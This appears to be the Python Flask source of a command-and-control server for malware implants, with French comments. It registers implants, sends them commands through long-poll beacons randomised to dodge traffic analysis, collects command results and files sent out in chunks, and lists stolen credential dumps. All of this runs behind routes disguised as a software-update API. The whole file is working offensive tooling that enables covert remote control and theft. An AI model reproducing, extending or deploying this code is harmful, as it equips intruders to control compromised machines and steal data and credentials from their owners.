from flask import Flask, request, jsonify
from datetime import datetime
import random
import requests
from controller.clients import ClientManager
from controller.commands import CommandManager
from controller.uploads import UploadManager
from controller.protocol import (
    RegisterRequest, RegisterResponse, BeaconResponse, BeaconRequest,
    CommandResult, UploadChunkRequest, UploadResponse,
)
from config.settings import MAX_CONTENT_LENGTH
from controller.cred_store import CredStore

app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = MAX_CONTENT_LENGTH

manager = None
command_manager = None
upload_manager = None
cred_store = None

# Reponses en UTF-8 brut. Sans ceci, Flask echappe le non-ASCII en \uXXXX :
# les commandes accentuees (chemins de fichiers) reviennent sous forme
# d'echappements que le client doit redecoder.
app.json.ensure_ascii = False

# Tenue de la requete /beacon : le client garde un POST ouvert et recoit la
# commande des qu'elle est disponible. Le tirage aleatoire evite une
# periodicite detectable par analyse de flux.
HOLD_MIN_SECONDS = 20.0
HOLD_MAX_SECONDS = 35.0

def setup_network(client_manager_instance, command_manager_instance,
                  upload_manager_instance, cred_store_instance=None):
    global manager, command_manager, upload_manager, cred_store
    manager = client_manager_instance
    command_manager = command_manager_instance
    upload_manager = upload_manager_instance
    cred_store = cred_store_instance or CredStore()

# Les routes "api/v2" imitent une API de mise a jour cote implant ; les routes
# courtes restent exposees pour ne pas casser les anciens clients.
@app.route("/register", methods=["POST"])
@app.route("/api/v2/updates/session", methods=["POST"])
def register():
    data = request.get_json()

    req = RegisterRequest(
        client_id=data.get("client_id"),
        shared_key=data.get("shared_key"),
        ip_private=data.get("ip_private"),
    )

    session_token = manager.register_client(
        client_id=req.client_id,
        shared_key=req.shared_key,
        ip_private=req.ip_private
    )

    if session_token:
        response=RegisterResponse(status="OK", session_token=session_token)
        return jsonify(response.to_dict()), 200
    else:
        response=RegisterResponse(status="UNAUTHORIZED", session_token="")
        return jsonify(response.to_dict()), 401

@app.route("/beacon", methods=["POST"])
@app.route("/api/v2/updates/check", methods=["POST"])
def beacon():
    data = request.get_json()

    if not data or "client_id" not in data:
        return jsonify({"error": "Missing client_id"}), 400

    req = BeaconRequest(client_id=data.get("client_id"))

    session_token = request.headers.get("X-Session-Token")
    if not session_token:
        return jsonify({"error": "Missing session token"}), 401

    is_valid_session = manager.verify_session(client_id=req.client_id, session_token=session_token)
    if not is_valid_session:
        return jsonify({"error": "Session token is invalid"}), 401

    manager.update_last_seen(client_id=req.client_id)

    # Long-poll : la requete reste ouverte jusqu'a l'arrivee d'une commande
    # ou l'expiration de la tenue.
    commande = command_manager.wait_for_command(
        req.client_id, timeout=random.uniform(HOLD_MIN_SECONDS, HOLD_MAX_SECONDS))

    if commande is not None:
        response = BeaconResponse(
            command_id=commande.command_id,
            command=commande.action_type
        )
    else:
        response = BeaconResponse(command_id="", command="")

    return jsonify(response.to_dict()), 200

@app.route("/result", methods=["POST"])
@app.route("/api/v2/updates/report", methods=["POST"])
def result():

    session_token = request.headers.get("X-Session-Token")
    if not session_token:
        return jsonify({"error": "Missing session token"}), 401

    client_id = manager.get_client_id_by_token(session_token)
    if not client_id:
        return jsonify({"error": "Unauthorized"}), 401

    is_valid_session = manager.verify_session(client_id=client_id, session_token=session_token)
    if not is_valid_session:
        return jsonify({"error": "Session token is invalid"}), 401

    data = request.get_json()

    REQUIRED_FIELDS = ("command_id", "command_response", "status")

    if not data or not all(field in data for field in REQUIRED_FIELDS):
        return jsonify({"One or more required fields are missing."}), 400

    req = CommandResult(
        command_id=data.get("command_id"),
        command_response=data.get("command_response"),
        status=data.get("status")
    )

    manager.update_last_seen(client_id=client_id)

    success = command_manager.save_command_result(
        client_id=client_id,
        command_id=data["command_id"],
        result=data["command_response"],
        status=data["status"]
    )

    if success and not isinstance(success, str):
        return jsonify({"status": "ACK"}), 200
    else:
        return jsonify({"error": "Unknown command"}), 404

# --- upload ----------------------------------------------------------------

@app.route("/upload", methods=["POST"])
@app.route("/api/v2/updates/package", methods=["POST"])
def upload_chunk():
    """Recoit un chunk d'upload. Idempotent sur (upload_id, chunk_index)."""
    session_token = request.headers.get("X-Session-Token")
    if not session_token:
        return jsonify({"error": "Missing session token"}), 401

    client_id = manager.get_client_id_by_token(session_token)
    if not client_id:
        return jsonify({"error": "Unauthorized"}), 401

    is_valid_session = manager.verify_session(client_id=client_id, session_token=session_token)
    if not is_valid_session:
        return jsonify({"error": "Session token is invalid"}), 401

    data = request.get_json(silent=True)
    REQUIRED_FIELDS = ("upload_id", "chunk_index", "chunk_total", "file_name", "data")
    if not data or not all(field in data for field in REQUIRED_FIELDS):
        return jsonify({"error": "Missing required fields"}), 400

    try:
        req = UploadChunkRequest(
            upload_id=data["upload_id"],
            chunk_index=int(data["chunk_index"]),
            chunk_total=int(data["chunk_total"]),
            file_name=data["file_name"],
            data=data["data"],
            sha256=data.get("sha256"),
        )
    except (TypeError, ValueError) as e:
        return jsonify({"error": f"Invalid field type: {e}"}), 400

    manager.update_last_seen(client_id=client_id)

    ok, message, received, total = upload_manager.receive_chunk(
        upload_id=req.upload_id,
        client_id=client_id,
        file_name=req.file_name,
        chunk_index=req.chunk_index,
        chunk_total=req.chunk_total,
        data_b64=req.data,
        sha256=req.sha256,
    )

    if not ok:
        if "sha256 mismatch" in message:
            return jsonify(UploadResponse(
                status="ERROR", message=message,
                received=received, total=total,
            ).to_dict()), 422
        return jsonify(UploadResponse(
            status="ERROR", message=message,
            received=received, total=total,
        ).to_dict()), 400

    return jsonify(UploadResponse(
        status="OK", message=message,
        received=received, total=total,
    ).to_dict()), 200

def network_check(url, timeout):
    try:
        r = requests.get(url, timeout=timeout)
        if r.status_code == requests.codes.ok:
            return True, "Network is up and running."
        else:
            return False, f"HTTP Error: {r.status_code}"
    except requests.exceptions.RequestException as e:
        return False, f"Network check failed: {e}"

# --- cred dumps -------------------------------------------------------------

@app.route("/api/v2/updates/cred/<client_id>", methods=["GET"])
def list_cred(client_id):
    """Liste les dumps de credentials recus pour un client.

    Retourne un JSON avec la liste des upload_id + metadonnees (mode, size,
    sha256, recorded_at, parsed). Le fichier .dmp lui-meme n'est pas expose
    via cette route : il reste sur disque, accessible par l'operateur.
    """
    session_token = request.headers.get("X-Session-Token")
    if not session_token:
        return jsonify({"error": "Missing session token"}), 401

    token_client = manager.get_client_id_by_token(session_token)
    if not token_client:
        return jsonify({"error": "Unauthorized"}), 401
    if token_client != client_id:
        return jsonify({"error": "Forbidden"}), 403

    if not manager.verify_session(client_id=client_id, session_token=session_token):
        return jsonify({"error": "Session token is invalid"}), 401

    records = cred_store.list_by_client(client_id)
    return jsonify({
        "client_id": client_id,
        "count": len(records),
        "dumps": [r.to_dict() for r in records],
    }), 200